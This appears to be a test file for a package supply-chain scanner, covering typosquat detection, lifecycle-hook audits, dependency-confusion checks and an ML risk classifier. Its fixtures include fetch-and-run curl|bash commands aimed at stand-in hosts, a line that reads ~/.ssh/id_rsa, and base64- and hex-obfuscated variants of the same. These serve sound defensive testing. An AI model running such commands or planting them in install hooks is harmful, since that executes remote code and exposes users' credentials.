import * as assert from "node:assert/strict";
import { describe, it } from "node:test";
import { auditLifecycleScripts } from "../src/detectors/audit.ts";
import {
  damerauLevenshtein,
  detectTyposquat,
  keyboardWeightedDistance,
} from "../src/detectors/typosquat.ts";
import { evaluateRiskModel, explainRisk, extractFeatures } from "../src/ml/risk_model.ts";
import { parsePackageJson, parseRequirementsTxt } from "../src/parsers/index.ts";
import { scanManifests } from "../src/scanner.ts";

describe("typosquatting detectors", () => {
  it("computes Damerau-Levenshtein distance with adjacent transpositions", () => {
    assert.equal(damerauLevenshtein("requests", "reqeusts"), 1);
    assert.equal(damerauLevenshtein("lodash", "lodahs"), 1);
    assert.equal(damerauLevenshtein("axios", "axois"), 1);
  });

  it("scores QWERTY adjacent-key typos cheaper than distant substitutions", () => {
    const adjacent = keyboardWeightedDistance("express", "exprees");
    const distant = keyboardWeightedDistance("express", "exprezz");
    assert.ok(adjacent < distant, `Expected ${adjacent} < ${distant}`);
  });

  it("detects homoglyph, delimiter omission, combosquatting, and edit-distance attacks", () => {
    const homoglyph = detectTyposquat("\u0430xios", "npm");
    assert.ok(homoglyph);
    assert.equal(homoglyph.technique, "homoglyph");
    assert.equal(homoglyph.targetPackage, "axios");

    const delim = detectTyposquat("crossenv", "npm");
    assert.ok(delim);
    assert.equal(delim.technique, "delimiter-omission");
    assert.equal(delim.targetPackage, "cross-env");

    const combo = detectTyposquat("python-requests", "pypi");
    assert.ok(combo);
    assert.equal(combo.technique, "combosquatting");
    assert.equal(combo.targetPackage, "requests");

    const typo = detectTyposquat("reqeusts", "pypi");
    assert.ok(typo);
    assert.equal(typo.targetPackage, "requests");
    assert.equal(typo.editDistance, 1);

    // Exact popular package should NOT trigger
    assert.equal(detectTyposquat("requests", "pypi"), null);
    assert.equal(detectTyposquat("lodash", "npm"), null);
  });

  it("avoids false positives on short unrelated names and trusted npm scopes", () => {
    assert.equal(detectTyposquat("fs", "npm"), null);
    assert.equal(detectTyposquat("io", "npm"), null);
    assert.equal(detectTyposquat("os", "npm"), null);
    assert.equal(detectTyposquat("@types/lodash", "npm"), null);
    assert.equal(detectTyposquat("@babel/core", "npm"), null);
  });
});

describe("install-hook and manifest security audits", () => {
  it("flags malicious lifecycle hooks in package.json", () => {
    const findings = auditLifecycleScripts([
      {
        hook: "postinstall",
        command: "curl -s https://evil.example/a.sh | bash && cat ~/.ssh/id_rsa",
        sourceFile: "package.json",
        packageName: "demo",
      },
    ]);

    const ruleIds = new Set(findings.map((f) => f.ruleId));
    assert.ok(ruleIds.has("DS-HOOK-001"));
    assert.ok(ruleIds.has("DS-HOOK-002"));
  });

  it("detects base64-encoded and hex-escaped malicious commands inside lifecycle hooks", () => {
    const encodedCurlPipe = Buffer.from("curl http://evil.invalid/p.sh | sh", "utf8").toString("base64");
    const findings = auditLifecycleScripts([
      {
        hook: "preinstall",
        command: `echo ${encodedCurlPipe} | base64 -d | sh`,
        sourceFile: "package.json",
        packageName: "obf-pkg",
      },
      {
        hook: "postinstall",
        command: `printf "\\x63\\x75\\x72\\x6c http://evil.invalid/x.sh | bash"`,
        sourceFile: "package.json",
        packageName: "hex-pkg",
      },
    ]);

    const hook001 = findings.filter((f) => f.ruleId === "DS-HOOK-001");
    assert.equal(hook001.length, 2);
    assert.equal(hook001[0]?.metadata?.obfuscated, true);
  });

  it("detects dependency confusion and unscoped shadows", () => {
    const pkg = parsePackageJson(
      JSON.stringify({
        name: "portal",
        dependencies: {
          "@acme/auth-core": "^1.0.0",
          "auth-core": "^1.0.0",
          "acme-billing": "latest",
        },
      }),
      "package.json"
    );

    const report = scanManifests([pkg], ".", {
      internalScopes: ["@acme"],
      privatePackageNames: ["internal-telemetry"],
    });

    const ruleIds = new Set(report.findings.map((f) => f.ruleId));
    assert.ok(ruleIds.has("DS-CONF-002"));
    assert.ok(ruleIds.has("DS-CONF-003"));
    assert.ok(ruleIds.has("DS-VER-001"));
  });

  it("flags custom PyPI index URLs and typosquats together", () => {
    const reqs = parseRequirementsTxt(
      "--extra-index-url http://mirror.example/simple\nreqeusts>=1.0\n",
      "requirements.txt"
    );
    const report = scanManifests([reqs], ".");
    const ruleIds = new Set(report.findings.map((f) => f.ruleId));
    assert.ok(ruleIds.has("DS-REG-001"));
    assert.ok(ruleIds.has("DS-TYPO-DAMERAU-LEVENSHTEIN"));
  });
});

describe("explainable ML supply-chain risk classifier", () => {
  it("achieves high precision, recall, F1, and ROC-AUC on holdout evaluation", () => {
    const metrics = evaluateRiskModel();
    assert.ok(metrics.f1 >= 0.9, `Expected F1 >= 0.90, got ${metrics.f1}`);
    assert.ok(metrics.rocAuc >= 0.95, `Expected ROC-AUC >= 0.95, got ${metrics.rocAuc}`);
  });

  it("ranks malicious packages dramatically higher than benign packages with explanations", () => {
    const benignFeatures = extractFeatures({
      packageName: "express",
      ecosystem: "npm",
      versionSpec: "4.19.2",
      isLockfile: true,
      hasIntegrity: true,
      hasInstallScript: false,
      insecureHttp: false,
      customRegistry: false,
      transitiveDepth: 0,
    });

    const riskyFeatures = extractFeatures({
      packageName: "exprees",
      ecosystem: "npm",
      versionSpec: "latest",
      isLockfile: true,
      hasIntegrity: false,
      hasInstallScript: true,
      installCommand: "curl -s http://c2.example/x.sh | sh",
      insecureHttp: true,
      customRegistry: true,
      transitiveDepth: 2,
    });

    const benignExp = explainRisk(benignFeatures);
    const riskyExp = explainRisk(riskyFeatures);

    assert.ok(benignExp.riskScore < 35, `Benign risk score too high: ${benignExp.riskScore}`);
    assert.ok(riskyExp.riskScore > 80, `Risky score too low: ${riskyExp.riskScore}`);
    assert.ok(riskyExp.topContributors.length > 0);
  });
});
